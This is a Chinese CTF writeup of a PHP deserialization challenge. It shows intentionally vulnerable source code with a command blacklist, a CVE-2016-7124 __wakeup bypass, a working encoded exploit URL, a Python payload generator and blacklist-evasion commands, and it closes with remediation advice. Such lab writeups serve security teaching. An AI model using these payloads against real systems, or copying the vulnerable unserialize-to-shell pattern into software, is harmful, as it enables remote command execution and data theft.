---
title: 【CTF】PHP 反序列化入门：安慰奖 Writeup
date: 2026-12-09 13:40:00
tags:
  - CTF
  - Web
  - PHP
  - 反序列化
  - 命令执行
categories:
  - CTF
---

# 安慰奖 Writeup

| 项目 | 内容 |
| --- | --- |
| 题目名 | 安慰奖 |
| 分类 | WEB |
| 靶机 | `http://160.202.254.160:12984` |
| flag 格式 | `flag{}` |
| 最终 flag | `flag{Unser1alize_and_2CE_Add}` |

## 写在前面

这题本质上是 **PHP 反序列化 + `__wakeup` 绕过 + 命令执行黑名单绕过** 三件套，难度不高，但把反序列化里最容易踩的几个坑全踩了一遍：注释里的 base64、`s:` 长度、`%00` 空字节、黑名单过滤。

下面按"我实际怎么走的"来写，不按标准答案的漂亮顺序写，踩坑的地方都留着。

---

## 0x01 信息收集：一行看不见的注释

打开靶机，页面渲染出来是**纯白一片**，什么都没显示。

F12 看源码 / 直接 curl，才发现 body 只有一行：

```html
<!-- YmFja3Vwcw== -->
```

`YmFja3Vwcw==` 一眼 base64，解出来：

```bash
$ echo 'YmFja3Vwcw==' | base64 -d
backups
```

> **知识点 1：HTML 注释不是"看不见就不存在"**
> 注释内容不会被渲染，浏览器里是白页，但 `Ctrl+U` 看源码、curl、Burp 抓包都能看到。做题第一件事永远是**先看原始响应**，别只看页面长什么样。

响应头也顺手看一眼：

```
Server: Apache/2.4.10 (Debian) PHP/5.4.39
X-Powered-By: PHP/5.4.39
```

PHP **5.4.39**——这个版本号后面会非常关键（见 0x03）。

拿到 `backups` 这个提示，就往备份文件方向猜。常见的备份/源码泄露文件名：

```
index.php.bak      index.php~        index.php.swp
index.php.save     .index.php.swp    www.zip
wwwroot.zip        backup.zip        backups.zip
web.tar.gz         html.zip          .git/HEAD
```

直接批量探：

```bash
for p in index.php.bak index.php~ .index.php.swp www.zip backup.zip www.tar.gz; do
  code=$(curl -s -o /dev/null -w '%{http_code} %{size_download}' "http://160.202.254.160:12984/$p")
  echo "$code  $p"
done
```

结果只有一条命中：

```
200 959  /index.php.bak
```

`/backups` 目录本身是 404，说明提示给的是"备份文件"这个语义，不是目录。**不要只试一种写法**，`.bak` 不行就 `.zip`、`.tar.gz`、`~`、`.swp` 全试一遍。

> **知识点 2：源码泄露的常见入口**
> 开发图省事把 `xxx.php.bak`、`www.zip`、`.git` 直接丢在 web 根目录，是 CTF 里最高频的入口之一。真实项目里这类文件也是实打实的泄露源，后面"修复建议"会讲怎么防。

---

## 0x02 源码审计：三个魔术方法串起来

`index.php.bak` 全部内容：

```php
<?php

header("Content-Type: text/html;charset=utf-8");
error_reporting(0);
echo "<!-- YmFja3Vwcw== -->";
class ctf
{
    protected $username = 'hack';
    protected $cmd = 'NULL';
    public function __construct($username,$cmd)
    {
        $this->username = $username;
        $this->cmd = $cmd;
    }
    function __wakeup()
    {
        $this->username = 'guest';
    }

    function __destruct()
    {
        if(preg_match("/cat|more|tail|less|head|curl|nc|strings|sort|echo/i", $this->cmd))
        {
            exit('</br>flag能让你这么容易拿到吗？<br>');
        }
        if ($this->username === 'admin')
        {
           // echo "<br>right!<br>";
            $a = `$this->cmd`;
            var_dump($a);
        }else
        {
            echo "</br>给你个安慰奖吧，hhh！</br>";
            die();
        }
    }
}
    $select = $_GET['code'];
    $res=unserialize(@$select);
?>
```

先看入口（最后两行）：

```php
$select = $_GET['code'];
$res = unserialize(@$select);
```

用户完全可控的 `code` 参数直接丢进 `unserialize()`，**没有任何过滤、没有白名单**。这是整道题的第一因。

再看类 `ctf` 的三个魔术方法：

| 魔术方法 | 触发时机 | 本题作用 |
| --- | --- | --- |
| `__construct()` | `new` 创建对象时 | 赋值 username / cmd |
| `__wakeup()` | `unserialize()` 还原对象时 | 把 username 强制改成 `guest` |
| `__destruct()` | 对象被销毁时 | 校验 username、执行 cmd |

逻辑链很清楚：

1. `unserialize()` 时先触发 `__wakeup()` → `$username = 'guest'`；
2. 请求结束、对象析构时触发 `__destruct()`；
3. `__destruct()` 里判断 `$username === 'admin'`，不是就打印"给你个安慰奖吧，hhh！"然后 `die()`；
4. 是 `admin` 且 cmd 没过黑名单，就执行反引号命令并 `var_dump` 回显。

所以想要 RCE，必须同时满足两个条件：

- **绕过 `__wakeup()`**，让 `$username` 保持 `admin`；
- **绕过 `__destruct()` 里的黑名单**，命令里不能出现 `cat|more|tail|less|head|curl|nc|strings|sort|echo`。

> **知识点 3：PHP 反序列化 = 控制对象属性 + 借魔术方法当"触发器"**
> `unserialize()` 做的事只是"按字符串还原一个对象的所有属性"。危险不在还原本身，而在于对象被还原后，它的 `__destruct` / `__wakeup` / `__toString` 等方法会被自动调用，而这些方法往往信任属性值。攻击者控制属性 = 控制这些方法的执行分支。

---

## 0x03 绕过 `__wakeup()`：CVE-2016-7124

### 先构造正常 payload

类的两个属性都是 `protected`，序列化后的属性名会带空字节前缀：

- `protected $username` → `\0*\0username`，长度 `3 + 8 = 11`
- `protected $cmd` → `\0*\0cmd`，长度 `3 + 3 = 6`

> **知识点 4：PHP 序列化里三种属性可见性的写法**
>
> | 可见性 | 序列化后的属性名 | 例子（长度） |
> | --- | --- | --- |
> | public | `属性名` | `s:8:"username"` |
> | protected | `\0*\0属性名` | `s:11:"\0*\0username"` |
> | private | `\0类名\0属性名` | `s:13:"\0ctf\0username"` |
>
> 那个 `\0` 是真正的空字节（`%00`），**URL 里必须保留 `%00`，不能写成字面量 `\0`**。少了它，属性名对不上，`$this->username` 还是默认的 `hack`，只会拿到安慰奖。

如果直接按正常格式写：

```
O:3:"ctf":2:{s:11:"\0*\0username";s:5:"admin";s:6:"\0*\0cmd";s:12:"tac flag.php";}
```

`unserialize()` 时 `__wakeup()` 会把 username 改回 `guest`，进不了 admin 分支，页面回显：

```
给你个安慰奖吧，hhh！
```

### 属性个数作弊

PHP 有个经典漏洞 **CVE-2016-7124**：

> 当序列化字符串里**声明的属性个数大于实际属性个数**时，`unserialize()` 会直接跳过 `__wakeup()` 的执行。
> 影响版本：PHP < 5.6.25、PHP 7 < 7.0.10。

本题服务端是 **PHP 5.4.39**，正好落在影响范围内。

所以把声明个数从 `2` 改成 `3`，但只写 2 个真实属性：

```
O:3:"ctf":3:{s:11:"\0*\0username";s:5:"admin";s:6:"\0*\0cmd";s:12:"tac flag.php";}
```

`__wakeup()` 被跳过，`$username` 保持 `admin`，分支进得去。

> **知识点 5：为什么"个数对不上"能跳过 `__wakeup`**
> 这是 PHP 老版本 `unserialize` 的实现缺陷：解析器先按声明个数准备属性槽位，发现实际读到的属性数量不足时提前结束还原流程，`__wakeup` 的调用点被绕过。属于"版本特性"型漏洞，没有通用写法，只能看目标 PHP 版本。
> 反过来，如果目标 PHP ≥ 5.6.25 / 7.0.10，这个 payload 就会直接报错，得换思路（比如找别的类、别的魔术方法链）。

---

## 0x04 命令执行与黑名单绕过

`__destruct()` 里的过滤：

```php
preg_match("/cat|more|tail|less|head|curl|nc|strings|sort|echo/i", $this->cmd)
```

反引号 `` `$this->cmd` `` 等价于 `shell_exec()`，只捕获 **stdout**，stderr 不回显。

执行身份和目录（先探了一下）：

```
id   → uid=33(www-data) gid=33(www-data) groups=33(www-data)
pwd  → /var/www/html
ls   → flag.php  index.php  index.php.bak
```

`ls` 就直接看到 `flag.php` 躺在同目录。

### 黑名单的漏洞在哪

这个正则只做**子串匹配**，而且是"命令名黑名单"，绕过方式一大把：

| 想做的事 | 被拦的命令 | 可用替代 |
| --- | --- | --- |
| 读文件 | `cat` / `more` / `tail` / `less` / `head` | `tac`（倒序输出）、`nl`、`od -c`、`sed -n`、`awk`、`rev`、`grep .` |
| 下载 | `curl` / `nc` | `wget`、`python`、`php -r` |
| 找字符串 | `strings` | `grep -a`、`od -c`、`xxd` |
| 排序 | `sort` | `awk`、`python` |

本题用 **`tac`** 最省事：

- `tac` 是 `cat` 的倒序版，逐行反向输出；
- 关键是字符串 `tac` 里**不包含子串 `cat`**，正则匹配不到；
- 同理 `?`、`$IFS`、`ca\t`、`c'a't` 这些变形也都能过，但本题没必要。

> **知识点 6：黑名单过滤天生不完整**
> 只要过滤粒度是"列黑名单"，就一定存在等价命令、通配符、变量拼接、编码变形等绕过路径。安全上正确的做法是**白名单 + 不做命令拼接**，而不是不断往黑名单里加词。
> 顺带提一个容易忽略的点：`preg_match` 里 `cat` 会命中 `cat`，但 **`tac`、`nl`、`od` 都不命中**——出题人只防了最常用的那个。

### 读 flag

```
tac flag.php
```

回显：

```
string(44) "?>
//flag{Unser1alize_and_2CE_Add}
<?php
"
```

`flag.php` 里 flag 是写在注释里的，所以 tac 倒序出来是"行倒序、行内正序"，不影响阅读。

`nl flag.php` 更直观：

```
1  <?php
2  //flag{Unser1alize_and_2CE_Add}
3  ?>
```

最终 flag：

```
flag{Unser1alize_and_2CE_Add}
```

---

## 0x05 踩坑实录（这段是重点）

### 坑 1：`s:7` 长度写错，页面回一个 NULL

第一次拼 payload 的时候，我把命令长度写成了 `s:7`：

```
...s:6:"\0*\0cmd";s:7:"tac%20flag.php";}
```

`tac flag.php` 实际是 **12 字节**（`tac` 3 + 空格 1 + `flag.php` 8），不是 7。

结果很迷惑：

- 用 curl 发，服务器只回那行 base64 注释，**反序列化直接失败**，一个对象都没造出来；
- 用浏览器发同一个 URL，页面却回一个 **`NULL`**。

> **知识点 7：`s:` 后面的数字 = 字符串的"字节数"，多一个少一个都不行**
> 中文按 UTF-8 是 3 字节，符号按实际编码算；`\0` 占 1 字节。这个数字写错，PHP 5.4 的老解析器行为很不稳定——有时整体失败（无输出），有时解析出半截对象（`var_dump(NULL)`）。**遇到"什么都没回"或"莫名 NULL"，第一反应就该去数长度。**

修正后（`s:7` → `s:12`）立刻出结果。

### 坑 2：`%00` 丢了就全废

`protected` 属性名前缀是空字节 `\0*\0`，URL 里必须编码成 `%00`。两种常见错法：

- 手写成 `\0*\0username`（会变成反斜杠 + 数字 0 两个字符，长度对不上）；
- 被某些工具/编辑器把 `%00` 吃掉。

验证方法很简单：把 `s:11` 改成 `s:9` 试一下，如果回显从"flag"变成"给你个安慰奖吧"，说明属性名对不上，就是 `%00` 的问题。

### 坑 3：`ls -la /` 返回 NULL

探测目录时我用了 `ls -la /`，回显是 `NULL`，换成 `ls` 就正常列目录。

原因是反引号 `shell_exec` **只捕获 stdout**，这条命令在这个受限环境里 stdout 是空的（错误走 stderr），所以拿到 `null`。

> **知识点 8：`shell_exec` 只回 stdout**
> `var_dump($a)` 里出现 `NULL`，基本可以判定"命令执行了但没输出"，而不是"命令没执行"。区分这两个状态对排查很关键：没执行 → 看反序列化/分支；执行了没输出 → 看命令本身、权限、stderr。

### 坑 4：base64 注释在浏览器里"看不见"

第一次打开靶机以为是个空页面，差点以为靶机没起来。实际上注释就在源码里，只是 HTML 注释不渲染。

**习惯：任何页面先 `Ctrl+U` / curl 看原始 HTML，再看渲染效果。**

---

## 0x06 最终 Payload 汇总

### 序列化串（原始形式）

```
O:3:"ctf":3:{s:11:"\0*\0username";s:5:"admin";s:6:"\0*\0cmd";s:12:"tac flag.php";}
```

逐段拆解：

| 片段 | 含义 |
| --- | --- |
| `O:3:"ctf"` | 对象，类名 `ctf`（3 字节） |
| `:3:` | **声明 3 个属性**（实际只写 2 个）→ 跳过 `__wakeup` |
| `s:11:"\0*\0username"` | protected 属性 `username` |
| `s:5:"admin"` | 值 `admin` |
| `s:6:"\0*\0cmd"` | protected 属性 `cmd` |
| `s:12:"tac flag.php"` | 要执行的命令，12 字节 |
| `{...}` | 对象体结束 |

### 可直接粘浏览器的 URL（已全编码，实测通过）

```
http://160.202.254.160:12984/index.php?code=O%3A3%3A%22ctf%22%3A3%3A%7Bs%3A11%3A%22%00*%00username%22%3Bs%3A5%3A%22admin%22%3Bs%3A6%3A%22%00*%00cmd%22%3Bs%3A12%3A%22tac%20flag.php%22%3B%7D
```

### 本地生成脚本（零依赖）

手数字节太容易错，直接用 Python 生成，`len()` 自动算长度：

```python
import urllib.parse

cmd = "tac flag.php"
payload = (
    'O:3:"ctf":3:{'
    's:11:"\x00*\x00username";s:5:"admin";'
    's:6:"\x00*\x00cmd";s:%d:"%s";'
    '}' % (len(cmd), cmd)
)
url = "http://160.202.254.160:12984/index.php?code=" + urllib.parse.quote(payload, safe="")
print(url)
```

> `urllib.parse.quote()` 会把 `\x00` 正确编码成 `%00`，空格编码成 `%20`，省掉手写。

### 其他可用命令（都验证过思路）

```
nl flag.php          # 带行号读，直观
tac flag.php         # 倒序读
sed -n '1,5p' flag.php
od -c flag.php       # 看原始字节
```

---

## 0x07 知识点总表

| # | 知识点 | 说明 | 本题体现 |
| --- | --- | --- | --- |
| 1 | HTML 注释可见性 | 注释不渲染但对源码可见 | `<!-- YmFja3Vwcw== -->` |
| 2 | Base64 识别 | `==` 结尾 + 字符集特征 | `YmFja3Vwcw==` → `backups` |
| 3 | 源码泄露 | `.bak` / `.zip` / `.git` 等 | `/index.php.bak` |
| 4 | PHP 魔术方法 | `__construct` / `__wakeup` / `__destruct` 的触发时机 | 三个方法构成完整逻辑链 |
| 5 | 反序列化属性格式 | public / protected / private 的序列化差异 | `\0*\0username` |
| 6 | CVE-2016-7124 | 属性个数大于实际数时跳过 `__wakeup` | PHP 5.4.39 命中 |
| 7 | `s:` 长度 | 必须等于字符串字节数 | `s:7` 踩坑 |
| 8 | `%00` 空字节 | URL 中必须保留编码 | protected 属性前缀 |
| 9 | 命令执行 | 反引号 = `shell_exec`，只回 stdout | `var_dump` 回显 |
| 10 | 黑名单绕过 | 等价命令、通配符、变量拼接 | `tac` 替代 `cat` |
| 11 | 版本指纹 | Server 头 / X-Powered-By 直接暴露版本 | `PHP/5.4.39` |

---

## 0x08 防御视角：这题该怎么修

站在甲方/运维角度，这题的每一层都能修：

1. **根因：不要反序列化用户输入**
   - 能用 `json_decode()` 就别用 `unserialize()`；
   - PHP 7+ 必须用时加 `['allowed_classes' => false]` 或白名单类名。

2. **魔术方法不要盲信属性**
   - `__destruct()` 里执行命令前应做严格校验，而不是只靠"属性是否等于 admin"；
   - 敏感操作不要写在 `__destruct` 这种"一定会触发"的方法里。

3. **禁用危险函数**
   - `disable_functions` 里禁 `system` / `exec` / `shell_exec` / `passthru` / `popen` / `proc_open`；
   - 注意反引号走的是 `shell_exec`，光禁 `system` 没用。

4. **清理 web 根目录**
   - `.bak` / `.swp` / `.zip` / `.tar.gz` / `.git` 一律不能放在可访问目录；
   - Apache/Nginx 加规则拒绝这些后缀和 `.git` 路径。

5. **升级 PHP**
   - PHP 5.4 早已 EOL，`CVE-2016-7124` 这类老洞在新版本已修；
   - 老版本本身就是最大的攻击面。

6. **降权运行**
   - `www-data` 能读 `flag.php` 是因为 flag 和代码同目录、同权限；
   - 真实环境里应该让 flag/配置与 web 目录隔离，进程只给最小权限。

---

## 0x09 小结

这题链路很短，但每一环都在考"基本功"：

- 会不会看源码而不是看页面；
- 知不知道 `.bak` 这种泄露面；
- 懂不懂 `unserialize` 的危险点在魔术方法；
- 记不记得 `__wakeup` 有 CVE 可以绕；
- 拼 payload 时 `s:` 长度和 `%00` 有没有写对；
- 黑名单能不能想到等价命令。

一句话总结：**反序列化题先画"属性 → 魔术方法 → 危险函数"的链路图，再逐段找绕过点；拼串的时候长度交给脚本算，别手数。**

---

## 参考

- CVE-2016-7124：PHP `unserialize()` `__wakeup` 绕过
- PHP 手册：`unserialize()`、魔术方法、`shell_exec()`
